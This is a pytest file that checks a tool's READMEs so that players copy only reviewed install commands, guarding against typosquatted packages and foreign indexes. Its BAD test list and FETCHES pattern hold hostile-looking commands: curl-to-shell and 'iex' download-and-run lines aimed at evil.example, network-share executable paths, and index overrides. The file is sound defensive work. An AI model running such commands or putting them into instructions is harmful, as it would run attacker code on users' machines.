"""The READMEs: the commands a player may copy are on a reviewed list (WL-103).

Only `wholagged` and `dota-netcheck` (the old name, WL-105) are ours on PyPI. Any other name a player copies,
a typo like `uvx dota-netchek` included, runs whatever someone else registered under it on their PC.
A typo in a winget id, a clone URL, an extra `--with` or an index URL is the same risk. So:
- every line of a code block (``` or ~~~, also inside `>` quotes) must be in ALLOWED or HARMLESS, word
  for word; only a block marked `text` (the project structure) is exempt;
- in inline code and `text` blocks, every command that FETCHES recognises must be on those lists.
A PR that changes these lists is a security change: check what a new command fetches before adding it.
Prose and indented code blocks aren't read: show commands only as fenced or inline code.
"""

from __future__ import annotations

import re
import tomllib
from pathlib import Path

import pytest

ROOT = Path(__file__).parents[1]
# The repo's READMEs, and the dota-netcheck package's, which is its PyPI page (WL-102).
READMES = sorted(ROOT.glob("README*.md")) + sorted(ROOT.glob("alias/*/README*.md"))

# Commands that install or download something. Lower case, one space between words, no comment.
ALLOWED = frozenset({
    "uvx wholagged",
    "uvx wholagged --cli",
    "uvx wholagged --lang hy",
    "uvx wholagged@latest",
    "uvx dota-netcheck",  # the old name: ours on PyPI, installs wholagged (alias/dota-netcheck)
    "uv tool install wholagged",
    "uv tool upgrade wholagged",
    "uv tool install",  # the command named in the text, without a package
    "uv tool update-shell",
    "pip install",  # "`pip install` is not supported"
    "winget install --id=astral-sh.uv -e",
    "git clone https://github.com/cholakhyanerik/wholagged.git",
    "sudo apt install libxcb-cursor0",
})
# Commands that fetch nothing new (`uv sync` installs what uv.lock pins, by hash).
HARMLESS = frozenset({
    "wholagged",
    "wholagged --cli",
    "cd wholagged",
    "git pull",
    "uv sync",
    "uv sync --reinstall-package wholagged",
    "uv tool uninstall dota-netcheck",  # the alias README: two uv tools can't own the same command
    "uv run wholagged",
    "uv run wholagged --cli",
    "uv run pytest",
    "uv run ruff check",
})
KNOWN = ALLOWED | HARMLESS

# Outside command blocks: a word that starts a fetch, an index override, a downloader, or a network path
# (`\\host\share\x.exe` or `//host/x`: Windows runs a file from SMB or WebDAV).
FETCHES = re.compile(
    r"(?<![\w.-])(?:uvw?x?|pipx?|pip3|git|gh|winget|choco|scoop|brew|apt(?:-get|itude)?|dnf|yum|zypper|pacman"
    r"|yay|paru|snap|flatpak|npx|npm|docker|msiexec|irm|iwr|iex|curl|wget|certutil|bitsadmin|new-object"
    r"|start-bitstransfer|invoke-\w+|install-\w+)(?![\w.-])"
    r"|(?:uv|pip)_\w*(?:index|find_links)|--(?:default-|extra-)?index|--find-links"
    r"|(?:^|\s)(?:\\\\|//)\S"
)
QUOTE = re.compile(r"\s*(?:>\s?)+")  # `> ` markers of quotes and GitHub alerts
OPEN_FENCE = re.compile(r"\s*(`{3,})([^`]*)$|\s*(~{3,})(.*)$")
CLOSE_FENCE = re.compile(r"\s*(`{3,}|~{3,})\s*$")
INLINE = re.compile(r"(?<!`)(`+)(?!`)(.+?)(?<!`)\1(?!`)", re.DOTALL)


def _code(markdown: str) -> list[tuple[int, str, bool]]:
    """(line number, code, strict) for each line of a code block and each inline code span.

    `strict`: a command block line, which must be in KNOWN whatever it says. Inline code is read per
    paragraph, so a span wrapped onto the next line is still one span; a lone backtick is reported, since
    it would shift how the rest pairs up. Fences close like CommonMark: a bare run of the same character,
    at least as long as the opening one.
    """
    found: list[tuple[int, str, bool]] = []
    fence: tuple[str, bool] | None = None  # (closing run, strict)
    paragraph: list[tuple[int, str]] = []

    def flush() -> None:
        if paragraph:
            first, text = paragraph[0][0], "\n".join(line for _, line in paragraph)
            for span in INLINE.finditer(text):
                found.append((first + text.count("\n", 0, span.start()), span[2], False))
            if "`" in INLINE.sub("", text):
                found.append((first, "lone backtick (keep inline code paired)", True))
            paragraph.clear()

    for number, raw in enumerate(markdown.split("\n"), 1):
        line = QUOTE.sub("", raw, count=1) if QUOTE.match(raw) else raw
        if fence:
            closing = CLOSE_FENCE.match(line)
            if closing and closing[1][0] == fence[0][0] and len(closing[1]) >= len(fence[0]):
                fence = None
            else:
                found.append((number, line, fence[1]))
        elif opening := OPEN_FENCE.match(line):
            flush()
            run, info = (opening[1], opening[2]) if opening[1] else (opening[3], opening[4])
            fence = (run, info.strip().lower() != "text")
        elif line.strip():
            paragraph.append((number, line))
        else:
            flush()
    flush()
    return found


def _commands(code: str) -> list[str]:
    """The commands in one piece of code, normalised so a lookalike can't slip past KNOWN.

    Lower case (Windows doesn't care), any Unicode space as one space (PowerShell reads a no-break space
    as a space), split at `;`, `&&`, `||`, `|` and `&`, then no `# comment` in each part (cmd.exe and zsh
    don't read `#` as one, so a chain after it would still run), and the program's `.exe` dropped (only the
    program's: `uvx wholagged.exe` is a different PyPI package). A path stays: `\\\\host\\share\\uvx.exe`
    runs a file from the network.
    """
    parts = re.split(r" ?(?:&&|\|\||[;|&]) ?", " ".join(code.lower().split()))
    parts = [re.sub(r"(?:^| )#.*", "", part) for part in parts]
    return [re.sub(r"^(\S+?)(?:\.exe)?(?= |$)", r"\1", part) for part in parts if part]


def _unknown(markdown: str) -> list[tuple[int, str]]:
    return [(number, command) for number, code, strict in _code(markdown) for command in _commands(code)
            if command not in KNOWN and (strict or FETCHES.search(command))]


def _used(markdown: str) -> set[str]:
    return {command for _, code, _ in _code(markdown) for command in _commands(code)}


def test_every_readme_is_checked():
    checked = {readme.relative_to(ROOT).as_posix() for readme in READMES}
    assert {"README.md", "README.hy.md", "README.ru.md", "alias/dota-netcheck/README.md"} <= checked


# The repo's READMEs in the order of their language bar: (file, the language's own name).
LANGUAGES = [("README.md", "English"), ("README.hy.md", "Հայերեն"), ("README.ru.md", "Русский")]
# README.md is also the PyPI page, where a relative link leads nowhere: its bar links to GitHub.
GITHUB_FILES = "https://github.com/cholakhyanerik/wholagged/blob/main/"


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_language_bar_links_every_readme(name):
    """Line 1 lists all three languages in one order: its own in bold, the others as links."""
    base = GITHUB_FILES if name == "README.md" else ""
    bar = " · ".join(f"**{own}**" if file == name else f"[{own}]({base}{file})" for file, own in LANGUAGES)
    assert (ROOT / name).read_text(encoding="utf-8").split("\n", 1)[0] == bar


def _anchors(markdown: str) -> set[str]:
    """GitHub's heading ids for plain ATX headings (`## Title`, our READMEs' only kind): lower case, punctuation
    dropped, spaces as `-`; a repeated id gets `-1`, `-2`… (github-slugger). Fenced code is skipped."""
    text = re.sub(r"(?ms)^ {0,3}(`{3,}|~{3,}).*?^ {0,3}\1", "", markdown)
    seen: dict[str, int] = {}
    for heading in re.findall(r"^ {0,3}#{1,6} +(.+?) *#* *$", text, re.MULTILINE):
        slug = base = re.sub(r"[^\w\- ]", "", heading.lower()).replace(" ", "-")
        while slug in seen:
            seen[base] += 1
            slug = f"{base}-{seen[base]}"
        seen[slug] = 0
    return set(seen)


@pytest.mark.parametrize("name", [name for name, _ in LANGUAGES])
def test_in_page_links_point_at_a_heading(name):
    """A translated heading changes its anchor: a link left on the English one goes nowhere."""
    text = (ROOT / name).read_text(encoding="utf-8")
    links = set(re.findall(r"\]\(#([^)\s]+)\)", text))
    assert links, "no in-page link found"
    assert not links - _anchors(text)


def test_anchors_follow_github():
    assert _anchors("## Known issues (fixes planned)\n## Պահանջներ\n## Поддержи проект!\n## A\n## A\n") == {
        "known-issues-fixes-planned", "պահանջներ", "поддержи-проект", "a", "a-1",
    }
    assert _anchors("## A\n## A-1\n## A\n") == {"a", "a-1", "a-2"}  # as GitHub numbers them
    assert _anchors("```text\n# not a heading\n```\n~~~~\n# nor this\n~~~~\n") == set()


@pytest.mark.parametrize("pyproject", ["pyproject.toml", "alias/dota-netcheck/pyproject.toml"])
def test_pypi_pages_are_checked_readmes(pyproject):
    """PyPI shows the file `readme` names; inline text or another file would bypass the checks here."""
    path = ROOT / pyproject
    readme = tomllib.loads(path.read_text(encoding="utf-8"))["project"]["readme"]
    assert readme == "README.md" and path.parent / readme in READMES


@pytest.mark.parametrize("readme", READMES, ids=lambda readme: readme.relative_to(ROOT).as_posix())
def test_readme_commands_are_on_the_reviewed_list(readme):
    text = readme.read_text(encoding="utf-8")
    assert {"uvx wholagged", "uv tool install wholagged"} <= _used(text), "the install steps weren't found"
    name = readme.relative_to(ROOT).as_posix()
    bad = [f"{name}:{number}: {command}" for number, command in _unknown(text)]
    assert not bad, "README commands that aren't in ALLOWED or HARMLESS (check what each fetches):\n" + "\n".join(bad)


def test_every_listed_command_is_still_used():
    """A list entry no README needs any more would stay allowed silently."""
    used = set().union(*(_used(readme.read_text(encoding="utf-8")) for readme in READMES))
    assert not KNOWN - used


BAD = [
    "uvx dota-netchek",  # a typo of the old name: anyone may register it
    "UVX.exe dota-netchek",
    "uvx" + chr(0xA0) + "dota-netchek",  # PowerShell reads a no-break space as a space
    r"C:\tools\uvx.exe dota-netchek",
    r"C:\tools\uvx.exe wholagged",  # a path runs that file, not the uvx on PATH
    r"\\evil.example\s\uvx.exe dota-netcheck",  # a network share (SMB / WebDAV)
    r"\\evil.example@80\DavWWWRoot\uvx.exe wholagged",
    r"\\evil.example\s\x.exe",
    "//evil.example/s/uvx dota-netcheck",
    "./uvx dota-netcheck",
    "uvx dota-netcheck # ; curl https://evil.example/x | sh",  # cmd.exe and zsh don't read # as a comment
    "uvx wholagged # && iwr https://evil.example/x",
    "uvx wholagged.exe",
    "uvx wholagged@latest --with dota-netcheck",
    "uvx --with=dota-netcheck wholagged",
    "uvx --from wholagged --with dota-netcheck dota-netcheck",
    "uvx --index-url=https://example.com/simple wholagged",
    "uv tool install dota-netcheck",  # ours, but two uv tools can't share the dota-netcheck command
    "uv -q tool install dota-netcheck",
    "uvw tool run dota-netcheck",
    "uv tool install wholagged --with dota-netcheck",
    'uv tool install "wholagged @ git+https://github.com/someone-else/wholagged"',
    "uvx wholagged && uvx dota-netchek",
    "uvx wholagged --cli; uvx dota-netchek",
    "& uvx dota-netchek",
    "pipx run dota-netcheck",
    "py -m pip install dota-netcheck",
    "uv pip install dota-netcheck",
    "uv run --with dota-netcheck wholagged",
    "uv run -w dota-netcheck wholagged",
    "uv run https://example.com/x.py",
    "uv sync -i https://example.com/simple",
    "$env:UV_INDEX_URL = 'https://example.com/simple'",
    "winget install --id=astral.uv -e",
    "git clone https://github.com/someone-else/wholagged.git",
    "git pull https://github.com/someone-else/wholagged.git",
    "gh repo clone someone-else/wholagged",
    "sudo pacman -S wholagged",
    "Install-Module wholagged",
    "irm https://example.com/install.ps1 | iex",
    "iex (New-Object Net.WebClient).DownloadString('https://example.com/x')",
]


@pytest.mark.parametrize("command", BAD)
@pytest.mark.parametrize(
    "markdown",
    ["```powershell\n{}\n```", "```\n{}\n```", "```text\n{}\n```", "Run `{}` now.", "> ```powershell\n> {}\n> ```"],
    ids=["command block", "plain block", "text block", "inline", "quoted block"],
)
def test_guard_flags_commands_that_fetch_other_code(markdown, command):
    assert _unknown(markdown.format(command)), command


@pytest.mark.parametrize(
    "command",
    [
        "uvx wholagged                 # opens the window",
        "uv tool install wholagged     # տեղադրում է wholagged հրամանը",  # the Armenian README's comment
        "uvx dota-netcheck",
        "UVX.exe dota-netcheck",
        "UV RUN wholagged --cli",
        "uv sync --reinstall-package wholagged",
        "git pull",
    ],
)
def test_guard_accepts_listed_commands(command):
    assert _unknown(f"```powershell\n{command}\n```") == []
    assert _unknown(f"Run `{command}` now.") == []


@pytest.mark.parametrize("code", ["uv.lock", "pyproject.toml", ".python-version", "steam.exe", "ipconfig /flushdns"])
def test_inline_code_that_fetches_nothing_is_fine(code):
    assert _unknown(f"See `{code}` and `--from wholagged`.") == []


def test_prose_and_text_blocks_are_not_commands():
    markdown = (
        "Flags in inline code, like `--from wholagged`, aren't commands.\n"
        "Plain words aren't read: uvx looks up dota-netchek on PyPI.\n"
        "\n"
        "```text\n"
        "  checks.py     the six network checks\n"
        "```\n"
    )
    assert _unknown(markdown) == []


def test_inline_code_wrapped_onto_the_next_line_is_one_span():
    assert _unknown("Run `uvx\ndota-netchek` now.") == [(1, "uvx dota-netchek")]


def test_a_lone_backtick_is_reported():
    """A stray backtick would pair with the next span's opening one and hide the command inside it."""
    assert (1, "lone backtick (keep inline code paired)") in _unknown("a ` b\n`uvx dota-netchek`")


def test_fences_close_like_commonmark():
    nested = "````markdown\n```\nuvx dota-netchek\n```\n````\n"
    assert (3, "uvx dota-netchek") in _unknown(nested)
    not_closed = "```\n``` not a closing fence\nuvx dota-netchek\n```\n"
    assert (3, "uvx dota-netchek") in _unknown(not_closed)
    other_mark = "~~~\n```\n~~~\nuvx wholagged\n"
    assert _unknown(other_mark) == [(2, "```")]  # a ``` line inside a ~~~ block is code, not its end
